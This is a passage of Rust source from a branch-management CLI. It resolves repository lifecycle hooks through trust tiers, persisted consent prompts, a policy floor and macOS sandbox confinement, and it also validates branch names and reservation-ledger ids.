        Scope::DbTeam => "db-team",
        Scope::WorkspaceFile => "workspace-file",
        Scope::User => "user",
        Scope::DbWorkspace => "db-workspace",
        Scope::Repo => "repo",
        Scope::DbRepo => "db-repo",
        Scope::RepoUser => "repo-user",
        Scope::Env => "environment",
        Scope::CliConfig => "cli-config",
        Scope::Flags => "command-line",
    }
}

/// The floor's verdict on a repo-provided `[branch]` lifecycle hook.
///
/// # This is the general mechanism, not a one-off env read (TPWI M17)
///
/// M16 folded the original hand-rolled `AH_THIRD_PARTY_GRANT` parse onto the
/// shared [`ah_config_types::session_trust`] classifier, which fixed the spelling
/// divergence (the one-off accepted only `1`/`true`, so `yes`/`on` read as *no
/// grant*). What remained was that this site still **made its own policy
/// decision**: it read the marker and decided that repo hooks are forbidden.
///
/// It now asks [`ah_config_types::policy_floor`] instead. `branch.pre-create` and
/// `branch.post-create` are security-critical keys with a
/// [`GrantFloor::ConfiguredScopesOnly`] grant rule, so the rule that neither an
/// untrusted scope **nor the invoking user's own input** may introduce a hook under
/// a grant lives in the floor's key table next to every other security-critical
/// key — and `ah config --explain-security` reports it from that same table rather
/// than from a second copy of the rule here.
///
/// [`GrantFloor::ConfiguredScopesOnly`]:
///     ah_config_types::policy_floor::GrantFloor::ConfiguredScopesOnly
///
/// The env read still happens exactly once, inside
/// [`SessionPolicy::from_env`], which is the one place this repository spells the
/// marker.
fn branch_hook_floor_refusal(
    kind: HookKind,
    scope: ah_config_types::policy_floor::ScopeRef,
    value: &str,
) -> Option<FloorRefusal> {
    let key = match kind {
        HookKind::PreCreate => SecurityCriticalKey::BranchPreCreate,
        HookKind::PostCreate => SecurityCriticalKey::BranchPostCreate,
    };
    let request = KeyRequest::single(key, scope, SecurityValue::text(value));
    apply_policy_floor(&[request], SessionPolicy::from_env())
        .first_refusal()
        .cloned()
}

/// Whether a session sandbox is active, so an untrusted `post-create` should be
/// confined to the branch write policy instead of running on the bare host.
fn session_sandbox_active() -> bool {
    if let Ok(mode) = std::env::var("AH_SANDBOX_MODE") {
        let m = mode.trim().to_ascii_lowercase();
        if !m.is_empty() && m != "disabled" && m != "none" && m != "off" {
            return true;
        }
    }
    std::env::var("AH_SANDBOXED")
        .map(|v| v == "1" || v.eq_ignore_ascii_case("true"))
        .unwrap_or(false)
}

/// What the user is told of a hook that was not run. `text` is the command's
/// [`CommandHook::audit_repr`], which hides no control character.
fn skipped_hook_message(kind: HookKind, scope: Scope, text: &str) -> String {
    let without = match kind {
        HookKind::PreCreate => "the branch is made without its check",
        HookKind::PostCreate => "what it sets up is missing in the branch",
    };
    format!(
        "skipped the `branch.{}` hook that the {} scope sets, because a sandboxed session does \
         not run the branch hooks of its repository or workspace, which would run on the host, \
         so {without} (command: {text})",
        kind.label(),
        scope_db_tag(scope),
    )
}

/// Whether the env-var non-interactive consent override is set.
fn env_consent_granted() -> bool {
    std::env::var("AH_BRANCH_TRUST_REPO_HOOKS")
        .map(|v| v == "1" || v.eq_ignore_ascii_case("true"))
        .unwrap_or(false)
}

/// The interpreter of a string hook that a layer of tier `tier` sets.
pub(crate) fn hook_shell_for(config: &ConfigResult, tier: ConfigScopeTier) -> Result<BuildShell> {
    let found = crate::config::command_shell_for(config, tier, SessionPolicy::from_env())?;
    Ok(found.shell)
}

/// The text of `hook` as it runs under `shell`, which a consent covers.
pub(crate) fn hook_text(hook: &CommandHook, shell: &BuildShell) -> String {
    let argv: Vec<String> = std::iter::once(shell.program())
        .chain(shell.args().iter().map(std::ffi::OsString::as_os_str))
        .map(|argument| argument.to_string_lossy().into_owned())
        .collect();
    hook.audit_repr_under(&argv)
}

/// The y/N question for an untrusted hook: the command as [`hook_text`] writes
/// it, the introducing scope, and the folder the consent holds for.
fn hook_consent_question(
    kind: HookKind,
    scope: Scope,
    command_text: &str,
    folder: Option<&str>,
) -> String {
    let holds = match folder {
        Some(folder) => format!(
            "The consent holds for this hook in the folder {}.",
            visible(&json!(folder).to_string())
        ),
        None => "The answer is not stored: the hook's folder is not known.".to_string(),
    };
    format!(
        "\nAn untrusted `branch.{}` hook was introduced by {} scope:\n    {command_text}\n\
         {holds}\nA consent covers the text of the command, not the scripts it calls.\n\
         This runs arbitrary code from the workspace. Run it? [y/N] ",
        kind.label(),
        scope_db_tag(scope)
    )
}

/// Interactive y/N consent prompt (only reached on a TTY). Prints
/// [`hook_consent_question`] to stderr and reads a single line.
fn prompt_hook_consent(question: &str) -> Result<bool> {
    let mut err = io::stderr();
    write!(err, "{question}")?;
    err.flush()?;
    let mut response = String::new();
    io::stdin().read_line(&mut response)?;
    Ok(response.trim().eq_ignore_ascii_case("y"))
}

/// The scope that a `[branch]` hook of the merged configuration counts as set
/// by. A hook with no recorded origin counts as a repository's.
pub(crate) fn hook_scope(
    provenance: &config_core::provenance::Provenance,
    provenance_key: &str,
) -> Scope {
    provenance.winner.get(provenance_key).copied().unwrap_or(Scope::Repo)
}

/// The folders whose configuration can give a value that needs consent.
#[derive(Clone, Copy, Default)]
pub(crate) struct ConsentFolders<'a> {
    /// The folder of the repository's `.agents/config.toml`.
    repository: Option<&'a Path>,
    /// The workspace's root folder, whose source gives the workspace file.
    workspace: Option<&'a Path>,
}

impl<'a> ConsentFolders<'a> {
    /// The folder of the repository and the root folder of the workspace.
    pub(crate) fn new(repository: Option<&'a Path>, workspace: Option<&'a Path>) -> Self {
        Self {
            repository,
            workspace,
        }
    }

    /// The folders `config` was resolved from.
    pub(crate) fn of(config: &'a ConfigResult) -> Self {
        Self {
            repository: config.paths.repo.as_deref().and_then(Path::parent).and_then(Path::parent),
            workspace: config
                .workspace
                .as_ref()
                .map(|resolution| resolution.workspace.root.as_path()),
        }
    }

    /// What a consent to a value of `scope` is stored under: the scope and the
    /// real path of the folder that gives the value. The path is this machine's;
    /// nothing in the folder names it.
    ///
    /// `None` when there is no such folder or its path is not UTF-8: then no
    /// stored consent applies, and none is stored.
    pub(crate) fn consent_scope(&self, scope: Scope) -> Option<String> {
        let folder = self.folder(scope)?;
        Some(format!("{}:{folder}", scope_db_tag(scope)))
    }

    /// The real path of the folder that gives a value of `scope`.
    pub(crate) fn folder(&self, scope: Scope) -> Option<String> {
        let folder = match scope {
            Scope::WorkspaceFile => self.workspace,
            _ => self.repository,
        }?;
        Some(dunce::canonicalize(folder).ok()?.to_str()?.to_string())
    }
}

/// Resolve a `[branch]` hook value, applying the security trust-tiering from
/// Configuration.md §"[branch] Section".
///
/// **Trust tiering:**
/// - A flag override (`--branch-pre/post-create`) or the `AH_BRANCH_*` env var is
///   an explicit, per-invocation instruction from the running user and is
///   TRUSTED — it runs without a prompt. Hooks from `user`/`org`/`system` scope
///   are likewise trusted.
/// - Under a **third-party BYOS grant** the policy floor decides by the layer
///   that sets the hook, whatever its tier and whatever was consented to
///   ([`branch_hook_floor_refusal`]): a flag's, a variable's, the managed file's,
///   a `--config` file's and an untrusted layer's hook is refused.
/// - `shell_for` gives the interpreter of a string for the tier of the layer
///   that sets it ([`hook_shell_for`]): a trusted layer's string never runs under
///   an untrusted layer's interpreter, and that of an untrusted layer's string is
///   part of its command text.
/// - A config-file hook whose winning scope is `repo` or `repo-user`, or that
///   has no recorded scope ([`hook_scope`]), is UNTRUSTED (arbitrary code
///   execution):
///   1. If the exact command text (+ introducing scope and
///      repository, [`ConsentFolders::consent_scope`]) was previously
///      consented (persisted in the local DB), it runs without a re-prompt.
///   2. Otherwise consent is obtained via `AH_BRANCH_TRUST_REPO_HOOKS=1`
///      (non-interactive override) or an interactive y/N prompt on a TTY. When
///      there is **no** TTY and no env override, the hook **fails closed**.
///   3. A granted consent is persisted keyed by the command-text hash +
///      introducing scope and repository, so the same text in another
///      repository prompts, and a **changed** command text hashes differently and
///      re-prompts (fail-closed until re-consented).
///
/// For a sandboxed session (`skipped` is given) an untrusted hook is not
/// resolved at all: the reason is added to `skipped`. Only a process that is in
/// an agent's sandbox already goes on with it.
async fn resolve_branch_hook(
    kind: HookKind,
    flag_override: Option<&str>,
    branch_config: Option<&BranchConfig>,
    provenance: &config_core::provenance::Provenance,
    repositories: ConsentFolders<'_>,
    shell_for: &impl Fn(ConfigScopeTier) -> Result<BuildShell>,
    skipped: Option<&mut Vec<String>>,
) -> Result<Option<ResolvedHook>> {
    let env_key = match kind {
        HookKind::PreCreate => "AH_BRANCH_PRE_CREATE",
        HookKind::PostCreate => "AH_BRANCH_POST_CREATE",
    };
    // The hook, the scope that sets it, and what a refusal calls its setter.
    let (hook, scope, setter) =
        if let Some(cmd) = flag_override.filter(|cmd| !cmd.trim().is_empty()) {
            // 1) Explicit flag override.
            let setter = (format!("`--branch-{}`", kind.label()), "flag");
            (CommandHook::Shell(cmd.to_string()), Scope::Flags, setter)
        } else if let Some(cmd) = std::env::var(env_key).ok().filter(|cmd| !cmd.trim().is_empty()) {
            // 2) Explicit env override.
            let setter = (format!("`{env_key}`"), "variable");
            (CommandHook::Shell(cmd), Scope::Env, setter)
        } else {
            // 3) Config-file hook — trust-tiered by introducing scope.
            let hook = branch_config.and_then(|b| match kind {
                HookKind::PreCreate => b.pre_create.clone(),
                HookKind::PostCreate => b.post_create.clone(),
            });
            let Some(hook) = hook.filter(|hook| !hook.is_effectively_empty()) else {
                return Ok(None);
            };
            let scope = hook_scope(provenance, kind.provenance_key());
            (hook, scope, (scope_db_tag(scope).to_string(), "layer"))
        };

    // Third-party BYOS grant floor, asked for every hook, before its
    // interpreter is looked up and before the consent store is opened: whether
    // the grant admits a hook depends on the layer that sets it, and neither a
    // trusted tier nor a consent answers that.
    let text = hook.audit_repr();
    if let Some(refusal) =
        branch_hook_floor_refusal(kind, provenance.policy_scope_ref(scope), &text)
    {
        let (name, what) = setter;
        bail!(
            "{refusal} (refusing the `branch.{}` hook that the {name} {what} sets: under a \
             third party's grant this {what} can't set a hook, and no consent changes that. \
             Value: {text})",
            kind.label(),
        );
    }

    // The deciding LAYER's tier: a workspace file is untrusted unless its
    // loaded revision is the enrolled one, so the scope alone cannot answer.
    let tier = provenance.trust_tier(scope);
    // A sandboxed session runs no hook of its repository or workspace: the
    // branch is made before the sandbox, so the hook would run on the host. A
    // process that is in an agent's sandbox already hands it down. Decided
    // before the interpreter and the consent store: no consent changes this.
    if let Some(skipped) = skipped.filter(|_| {
        tier == ConfigScopeTier::Untrusted
            && !ah_local_db::daemon_db_key::process_runs_in_agent_sandbox()
    }) {
        skipped.push(skipped_hook_message(kind, scope, &text));
        return Ok(None);
    }
    let shell = shell_for(tier)?;
    if tier != ConfigScopeTier::Untrusted {
        return Ok(Some(ResolvedHook {
            hook,
            untrusted: false,
            shell,
        }));
    }
    let scope_tag = scope_db_tag(scope);
    let command_text = hook_text(&hook, &shell);

    // (a) Persisted per-command consent — a previously consented (identical)
    // command runs without re-prompting.
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let store = HookConsentStore::new(db.pool());
    let consent_scope = repositories.consent_scope(scope);
    let consented = match &consent_scope {
        Some(consent_scope) => {
            store.is_consented(kind.provenance_key(), &command_text, consent_scope).await?
        }
        None => false,
    };
    if consented {
        tracing::info!(
            target: "ah::branch::hooks",
            hook = kind.label(),
            scope = scope_tag,
            "running previously-consented repo-scope branch hook"
        );
        return Ok(Some(ResolvedHook {
            hook,
            untrusted: true,
            shell,
        }));
    }

    // (b) Obtain consent: env override, else interactive TTY prompt, else fail
    // closed (CI / non-interactive).
    let granted = if env_consent_granted() {
        true
    } else if io::stdin().is_terminal() && io::stderr().is_terminal() {
        // The question goes to standard error: asked only where it is seen.
        let folder = repositories.folder(scope);
        prompt_hook_consent(&hook_consent_question(
            kind,
            scope,
            &command_text,
            folder.as_deref(),
        ))?
    } else {
        false
    };
    if !granted {
        bail!(
            "refusing to run untrusted `branch.{}` hook introduced by {scope_tag} scope \
             (arbitrary code execution). Consent is required: run interactively on a TTY to \
             approve it, or re-run with AH_BRANCH_TRUST_REPO_HOOKS=1 to consent. Value: {command_text}",
            kind.label(),
        );
    }

    // (c) Persist consent keyed by command-text hash + introducing scope and
    // repository, so it is not re-prompted there, and a CHANGED command
    // re-prompts. Also audit-log it.
    if let Some(consent_scope) = &consent_scope {
        store
            .record_consent(kind.provenance_key(), &command_text, consent_scope)
            .await
            .context("failed to persist branch-hook consent record")?;
    }
    tracing::warn!(
        target: "ah::branch::hooks",
        hook = kind.label(),
        scope = scope_tag,
        command = %command_text,
        "consented to run repo-scope branch hook (persisted)"
    );
    Ok(Some(ResolvedHook {
        hook,
        untrusted: true,
        shell,
    }))
}

/// Run an untrusted `post-create` hook confined to the branch's write policy.
///
/// **macOS:** the hook runs under `sandbox-exec` with a Seatbelt profile that
/// allows reads everywhere but confines writes to the branch `exec_path` (plus
/// the standard temp dirs) and denies network — so a hostile repo hook cannot
/// write outside the branch view or reach the host. When `sandbox-exec` is
/// unavailable the hook falls back to an unconfined run with a loud warning.
///
/// **Other platforms:** namespace/branch-policy confinement of a single hook
/// command is not yet wired here; the hook runs with `cwd = exec_path` and a
/// warning notes the confinement is deferred to the platform sandbox.
///
/// **Interpreter:** the confined run deliberately pins `/bin/sh` rather than the
/// configured [`crate::config::command_shell`], because the Seatbelt profile
/// below carries a fixed exec allowlist and an arbitrary configured interpreter
/// (a Nix-store path, a Homebrew `bash`) would not be covered by it. `/bin/sh`
/// is the same POSIX family the unconfined default resolves to, so the two
/// agree for every unconfigured host; a `command-execution-shell*` override does
/// not apply under confinement.
#[cfg(target_os = "macos")]
fn run_branch_hook_confined(
    label: &str,
    hook: &CommandHook,
    exec_path: &Path,
    ctx: &BranchContext<'_>,
    shell: &BuildShell,
) -> Result<()> {
    use ah_sandbox_macos::SbplBuilder;

    // `sandbox-exec` must exist for confinement; otherwise run unconfined but
    // warn (never silently drop the confinement request).
    let sandbox_exec = Path::new("/usr/bin/sandbox-exec");
    if !sandbox_exec.exists() {
        tracing::warn!(
            target: "ah::branch::hooks",
            "sandbox-exec unavailable; running untrusted post-create hook UNCONFINED"
        );
        return run_branch_hook(label, hook, exec_path, ctx, shell);
    }

    // Confine writes to the branch exec_path (canonicalized for Seatbelt) plus
    // the shared temp dirs and /dev; read-only everywhere else; no network. The
    // per-user `$TMPDIR` (`/var/folders/...`) is deliberately NOT allowed, so a
    // hostile hook cannot reach a sibling workspace that happens to live under
    // the same temp root — writes are boxed to the branch view.
    let canonical = exec_path.canonicalize().unwrap_or_else(|_| exec_path.to_path_buf());
    let exec_str = canonical.to_string_lossy().to_string();
    let mut builder = SbplBuilder::new()
        .allow_read_subpath("/")
        .allow_write_subpath(&exec_str)
        .allow_write_subpath("/tmp")
        .allow_write_subpath("/private/tmp")
        .allow_write_subpath("/dev")
        // The profile denies process-exec by default; permit the shell + system
        // binaries (and binaries inside the branch) so legit bootstrap commands
        // still run while writes stay confined.
        .allow_exec_subpath("/bin")
        .allow_exec_subpath("/usr/bin")
        .allow_exec_subpath("/usr/local/bin")
        .allow_exec_subpath("/usr/lib")
        .allow_exec_subpath("/System/Library")
        .allow_exec_subpath(&exec_str)
        .allow_file_map_executable()
        .harden_process_info()
        .allow_process_fork();
    if Path::new("/nix/store").exists() {
        builder = builder.allow_exec_subpath("/nix/store");
    }
    let profile = builder.build();

    let mut command = Command::new(sandbox_exec);
    command.arg("-p").arg(&profile);
    match hook {
        CommandHook::Shell(script) => {
            // Use a hermetic POSIX shell (`/bin/sh`) for the confined run so the
            // Seatbelt exec allowlist does not have to cover the user's login
            // shell (which may be a Nix-store symlink path).
            command.arg("/bin/sh").arg("-c").arg(script);
        }
        CommandHook::Argv(argv) => {
            command.args(argv);
        }
    }
    command.current_dir(exec_path);
    apply_branch_env(&mut command, ctx);
    let status = command
        .status()
        .with_context(|| format!("failed to spawn confined branch {label} hook"))?;
    if !status.success() {
        bail!("confined branch {label} hook exited with status {status}");
    }
    Ok(())
}

/// Non-macOS fallback: confinement of a single untrusted `post-create` command
/// is deferred to the platform sandbox. Runs with `cwd = exec_path` and warns.
#[cfg(not(target_os = "macos"))]
fn run_branch_hook_confined(
    label: &str,
    hook: &CommandHook,
    exec_path: &Path,
    ctx: &BranchContext<'_>,
    shell: &BuildShell,
) -> Result<()> {
    tracing::warn!(
        target: "ah::branch::hooks",
        "sandbox confinement of untrusted post-create is deferred on this platform; \
         running with cwd = exec_path only"
    );
    run_branch_hook(label, hook, exec_path, ctx, shell)
}

/// Run a `[branch]` lifecycle hook, exporting the `AH_BRANCH_*` environment.
///
/// `shell` is the resolved interpreter for the `Shell` hook form — see
/// [`crate::config::command_shell`]. Passing it in (rather than resolving here)
/// keeps the decision with the code that holds the merged configuration, and
/// makes the contract unit-testable without a config file on disk.
///
/// # Why `sh` and not `$SHELL`
///
/// This path previously ran `Shell` hooks under `$SHELL`, falling back to
/// `/bin/sh`. `$SHELL` names the user's *login* shell, which is a personal,
/// per-machine preference — so the same hook, committed to a repository's
/// `[branch]` configuration, was interpreted by `fish` on one developer's
/// machine, `zsh` on another's, `bash` in CI, and `/bin/sh` under any launcher
/// that does not export `SHELL` (cron, systemd, a GUI-spawned daemon). A hook
/// using POSIX syntax that fish rejects, or fish syntax that `sh` rejects,
/// therefore failed for *some* of the people sharing the configuration. That is
/// the exact "correct on one machine, not everywhere" class this contract
/// exists to remove, and it is not something the user chose: nobody sets
/// `$SHELL` intending to select a script interpreter.
///
/// `sh` is also what the surface already promised —
/// [`ah_config_types::branch::CommandHook::Shell`] documents the form as
/// "interpreted by the platform shell (`sh -c` / `cmd /C`)" — what
/// [`run_branch_hook_confined`] has always used on macOS, and what every other
/// command-string site in the repository does. A user who genuinely wants a
/// different interpreter now says so in configuration
/// (`command-execution-shell = "fish -c"`, or `-<os>` for one platform), where
/// the choice is explicit, reviewable, and identical for everyone who checks
/// the repository out.
fn run_branch_hook(
    label: &str,
    hook: &CommandHook,
    cwd: &Path,
    ctx: &BranchContext<'_>,
    shell: &BuildShell,
) -> Result<()> {
    let mut command = build_hook_command(hook, shell);
    command.current_dir(cwd);
    apply_branch_env(&mut command, ctx);
    let status = command.status().with_context(|| {
        // Name the interpreter and how to change it: a failure to spawn is most
        // often "the configured shell is not installed", which is invisible
        // otherwise.
        format!(
            "failed to spawn branch {label} hook under {}. {}",
            visible(&shell.describe()),
            visible(&shell.hint())
        )
    })?;
    if !status.success() {
        bail!("branch {label} hook exited with status {status}");
    }
    Ok(())
}

/// [`run_branch_hook`] for an interpose branch: the hook runs bound to the
/// branch at the source path, as `ah branch exec` runs a command
/// ([`crate::branch_interpose::bind_command`]), so what it writes goes into
/// the branch and not into the source.
fn run_branch_hook_bound(
    label: &str,
    hook: &CommandHook,
    view: &crate::branch_context::InterposeView,
    ctx: &BranchContext<'_>,
    shell: &BuildShell,
) -> Result<()> {
    let mut command = build_hook_command(hook, shell);
    apply_branch_env(&mut command, ctx);
    let program = command.get_program().to_os_string();
    crate::branch_interpose::bind_command(
        ctx.branch_id,
        view,
        &view.source_path,
        &program,
        &mut command,
    )
    .with_context(|| format!("cannot run the branch {label} hook bound to the branch"))?;
    let status = command.status().with_context(|| {
        format!(
            "failed to spawn branch {label} hook under {}. {}",
            visible(&shell.describe()),
            visible(&shell.hint())
        )
    })?;
    if !status.success() {
        bail!("branch {label} hook exited with status {status}");
    }
    Ok(())
}

/// Build the process that runs a `[branch]` lifecycle hook.
///
/// The `Argv` form is spawned directly — no interpreter is involved, which is
/// the whole point of that form. The `Shell` form is a *command string*, and
/// choosing its interpreter is **not** decided here: it is the single
/// `command-execution-shell*` contract owned by
/// [`ah_starting_point::build_shell`], resolved by the caller from merged
/// configuration.
///
/// This used to be a fourth private copy of the interpreter rule, and it had
/// drifted from all three others in two ways that mattered:
///
/// - On Windows it spawned a bare `cmd` and passed the script through
///   `Command::arg`, which applies `CommandLineToArgvW` escaping that `cmd.exe`
///   does not understand — so a hook such as `echo done>>"C:\out dir\log.txt"`
///   reached `cmd.exe` with backslash-escaped quotes and failed. `BuildShell`
///   uses `%ComSpec%` and `ShellQuoting::CmdRaw` precisely to avoid that.
/// - On Unix it used `$SHELL`, the user's *login* shell, so a hook committed to
///   a repository ran under `fish`/`zsh`/`nu` on one developer's machine and
///   `bash` on another's. See [`run_branch_hook`] for that decision.
fn build_hook_command(hook: &CommandHook, shell: &BuildShell) -> Command {
    match hook {
        CommandHook::Shell(script) => shell.command(script),
        CommandHook::Argv(argv) => {
            let mut c = Command::new(&argv[0]);
            c.args(&argv[1..]);
            c
        }
    }
}

/// Whether `ah branch create` will end up using the AgentHarborFS provider, computed
/// without touching/mutating the filesystem so the obligation can be recorded
/// before allocation.
fn create_uses_agentharborfs(
    fs_snapshots: FsSnapshotsType,
    working_copy: WorkingCopyMode,
    source_dir: &Path,
) -> bool {
    let (effective, _diag) = crate::agent::workspace::resolve_workspace_prepare_fs_snapshots(
        fs_snapshots,
        working_copy,
        crate::agent::workspace::detect_best_cow_provider(source_dir),
    );
    matches!(
        effective,
        FsSnapshotsType::AgentHarborFs
            | FsSnapshotsType::AgentHarborFsFuse
            | FsSnapshotsType::AgentHarborFsInterpose
            | FsSnapshotsType::AgentHarborFsFskit
    )
}

/// Provision an AgentHarborFS-backed branch, recording the R1/R2 obligation through
/// the M13/M16 resource-intent ledger (the `AgentHarborFsBranch` bucket) with genuine
/// record-before-allocate ordering: the intent is committed first, then the
/// workspace is prepared inside the provision closure, and the prepared
/// `cleanup_token` (or `exec_path`) is written back as the resource identity.
///
/// NOTE: durable-ledger recording for the *non-AgentHarborFS* providers (git/zfs/
/// Other providers retain their cleanup-token contract. ZFS write-ahead is
/// handled by `WorkspacePrepareArgs::prepare_with_zfs_intent` (M19).
/// The ledger store a branch's allocation commits its obligation through:
/// one that commits `parent`, the branch's genesis parent, with the
/// branch's ownership root ([`ResourceIntentStore::with_branch_parent`]).
fn genesis_store(
    pool: &sqlx::AnyPool,
    branch_id: &str,
    parent: Option<&str>,
) -> ResourceIntentStore {
    let store = ResourceIntentStore::new(pool);
    match parent {
        Some(parent) => store.with_branch_parent(branch_id, parent),
        None => store,
    }
}

async fn provision_agentharborfs_branch_with_obligation(
    owner_id: &str,
    parent: Option<&str>,
    prepare_args: WorkspacePrepareArgs,
) -> Result<WorkspacePrepareOutput> {
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let store = genesis_store(db.pool(), owner_id, parent);
    let provider = crate::agent::branch::branch_ledger_provider();

    let out_slot: std::sync::Arc<std::sync::Mutex<Option<WorkspacePrepareOutput>>> =
        Default::default();
    let out_capture = out_slot.clone();

    crate::agent::branch::provision_branch_intent(&store, owner_id, provider, move |_intent| {
        async move {
            let output = prepare_args.prepare().await?;
            // The concrete resource handle recorded at R2: prefer the provider's
            // cleanup token, falling back to the exec path.
            let identity = output
                .cleanup_token
                .clone()
                .unwrap_or_else(|| output.exec_path.to_string_lossy().into_owned());
            *out_capture.lock().expect("output slot") = Some(output);
            Ok(identity)
        }
    })
    .await?;

    let captured = out_slot.lock().expect("output slot").take();
    captured.ok_or_else(|| anyhow::anyhow!("branch allocation did not produce a workspace output"))
}

/// Tear down a just-created branch when a post-create hook fails, using the
/// provider-specific cleanup keyed by the `cleanup_token`.
async fn cleanup_created_branch(output: &WorkspacePrepareOutput) -> Result<()> {
    let Some(token) = output.cleanup_token.as_deref() else {
        return Ok(());
    };
    if token.is_empty() {
        return Ok(());
    }
    (WorkspaceCleanupArgs {
        cleanup_token: token.to_string(),
        exec_path: output.exec_path.clone(),
    })
    .run(None)
    .await
    .with_context(|| format!("failed to clean up newly created branch {token}"))
}

fn branch_creation_failure_with_cleanup(
    error: anyhow::Error,
    cleanup: Result<()>,
    cleaned_context: &'static str,
    retryable_context: &'static str,
) -> anyhow::Error {
    match cleanup {
        Ok(()) => error.context(cleaned_context),
        Err(cleanup_error) => error.context(format!("{retryable_context}: {cleanup_error:#}")),
    }
}

/// Emit the `ah branch create` machine/human contract (byte-compatible with the
/// removed `ah agent workspace prepare --json`, plus `branch_id`).
fn emit_branch_create_output(
    output: &WorkspacePrepareOutput,
    json: bool,
    name: Option<&str>,
) -> Result<()> {
    if json {
        writeln!(io::stdout(), "{}", serde_json::to_string(output)?)?;
    } else {
        writeln!(
            io::stdout(),
            "Prepared workspace at: {}",
            output.exec_path.display()
        )?;
        writeln!(
            io::stdout(),
            "Branch ID: {}",
            output.branch_id.as_deref().unwrap_or("-")
        )?;
        // The name is the handle `ah branch exec` / `enter` take, so a create
        // that accepted one has to say so — otherwise the user has to guess
        // whether it was recorded.
        if let Some(name) = name {
            writeln!(io::stdout(), "Branch name: {name}")?;
        }
        writeln!(io::stdout(), "Working copy mode: {}", output.working_copy)?;
        writeln!(io::stdout(), "Provider: {}", output.provider)?;
        match output.cleanup_token.as_deref() {
            Some(token) => writeln!(io::stdout(), "Cleanup token: {token}")?,
            None => writeln!(io::stdout(), "Cleanup token: (none)")?,
        }
        if let Some(branch) = output.task_branch.as_deref() {
            writeln!(io::stdout(), "Task branch: {branch}")?;
        }
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// `ah branch exec` / `ah branch enter` / bare `ah branch`
//
// These are the two commands `specs/Composable-Branch-Agent-Workflow.md` builds
// the branch-agent workflow out of: `exec` runs one command in a branch and
// reports its status, `enter` drops the user into the branch, and bare
// `ah branch` picks one interactively. All three are **local only** — a working
// copy is a directory on this host's filesystem, and there is no REST endpoint
// that runs a process in a branch, so an ambient remote target is ignored rather
// than silently redirecting the launch somewhere it cannot happen.
// ---------------------------------------------------------------------------

/// The longest a `--name` may be, and the characters it may not contain.
///
/// Long enough for `task-<uuid>`-shaped names the task manager mints, short
/// enough that the name stays a handle. Whitespace and control characters are
/// refused because a name is typed on a command line and pasted into
/// diagnostics: `ah branch exec "my branch"` that silently worked would make
/// `ah branch list` output unquotable and unscriptable.
const MAX_BRANCH_NAME_LEN: usize = 128;

/// Check a `--name` before anything is allocated.
///
/// The one rule with teeth beyond hygiene is that a name may not have the shape
/// of a branch **id**: resolution tries ids first, so a name shaped like an id
/// could only ever be unreachable, and a name that shadowed a real id would make
/// `ah branch exec <that id>` enter a different branch.
fn validate_branch_name(name: &str) -> Result<()> {
    if name.is_empty() {
        bail!("a branch name cannot be empty");
    }
    if name.chars().count() > MAX_BRANCH_NAME_LEN {
        bail!(
            "branch name is {} characters; the limit is {MAX_BRANCH_NAME_LEN}",
            name.chars().count()
        );
    }
    if let Some(bad) = name.chars().find(|c| c.is_whitespace() || c.is_control()) {
        bail!(
            "branch name '{name}' contains {:?}; a name must be a single word so it can be \
             passed to `ah branch exec` and printed by `ah branch list` without quoting",
            bad
        );
    }
    if looks_like_branch_id(name) {
        bail!(
            "branch name '{name}' has the shape of a branch id; ids are resolved first, so \
             such a name could never be used — pick a different name"
        );
    }
    Ok(())
}

/// The ownership-root id a local `ah branch create` allocates under: the one
/// the caller already committed a record for (`--branch-id`), after checking it
/// has the shape `ah` mints, or a fresh one.
fn branch_id_for_create(requested: Option<&str>) -> Result<String> {
    match requested {
        Some(id) if looks_like_branch_id(id) => Ok(id.to_string()),
        Some(id) => bail!("--branch-id '{id}' is not a branch id (expected `branch-<uuid>`)"),
        None => Ok(crate::agent::branch::new_branch_owner_id()),
    }
}

/// Open the ledger the `--branch-id` guard consults, and describe it for the
/// refusal message.
///
/// The launch that reserved the branch committed its obligation to its own
/// ledger. When that ledger is a SQLite file the launcher names it in
/// [`ah_local_db::WORKSPACE_RESERVATION_LEDGER_ENV`], and the guard
/// opens that file **read-only** (it never creates, migrates or writes it, and
/// a file that does not exist refuses the id). Without the variable the launch
/// was made by the daemon's own server, whose ledger is the daemon's default
/// database. The variable only chooses where to look; the id must still be
/// named by an open obligation there, so it cannot be used to pick a branch
/// nothing reserved. Specification: `specs/Agent-Session-Supervision.md`
/// section 3.1, rule 7.
async fn open_reservation_ledger() -> Result<(sqlx::AnyPool, String)> {
    match reservation_ledger_path(std::env::var_os(
        ah_local_db::WORKSPACE_RESERVATION_LEDGER_ENV,
    ))? {
        Some(path) => {
            let pool = ah_local_db::connection::open_sqlite_read_only(&path)
                .await
                .with_context(|| format!("open the reservation ledger {}", path.display()))?;
            Ok((pool, path.display().to_string()))
        }
        None => {
            let db = crate::agent::branch::open_branch_intent_db().await?;
            Ok((
                db.pool().clone(),
                "the daemon's default database".to_string(),
            ))
        }
    }
}

/// The ledger file a launcher named, if any. An empty value is a mistake, not
/// "unset": silently falling back to the daemon's database would hide it.
fn reservation_ledger_path(value: Option<std::ffi::OsString>) -> Result<Option<PathBuf>> {
    match value {
        None => Ok(None),
        Some(path) if path.is_empty() => bail!(
            "{} is set but empty; name the SQLite file that holds the reservation or unset it",
            ah_local_db::WORKSPACE_RESERVATION_LEDGER_ENV
        ),
        Some(path) => Ok(Some(PathBuf::from(path))),
    }
}

/// Refuse a `--branch-id` that no open session obligation names
/// (`specs/Agent-Session-Supervision.md` section 3.1, rule 7). The obligation
/// is committed before the allocator runs, so the only legitimate caller finds
/// it already there.
async fn ensure_open_obligation_names_branch(pool: &sqlx::AnyPool, branch_id: &str) -> Result<()> {
    if ah_local_db::SessionObligationStore::open_obligation_names_branch(pool, branch_id)
        .await
        .context("read the session obligations that name branches")?
    {
        return Ok(());
    }
    bail!(
        "--branch-id '{branch_id}' is not named by an open session obligation; the flag hands          the allocator the branch a launch already reserved and cannot choose one"
    )
}

/// Whether a string has the shape `ah` mints branch ids in (`branch-<uuid>`).
fn looks_like_branch_id(value: &str) -> bool {
    value
        .strip_prefix("branch-")
        .is_some_and(|rest| uuid::Uuid::parse_str(rest).is_ok())
}

/// Why a branch argument could not be turned into a working copy to run in.
///
/// Each variant is a distinct fact a user can act on, which is the point: the
/// failure this replaces was a single "not found" that covered a branch that was
/// deleted, a branch whose clone had been unmounted, and a typo alike.
#[derive(Debug)]
enum UnenterableBranch {
    /// Nothing on this host knows this id or name.
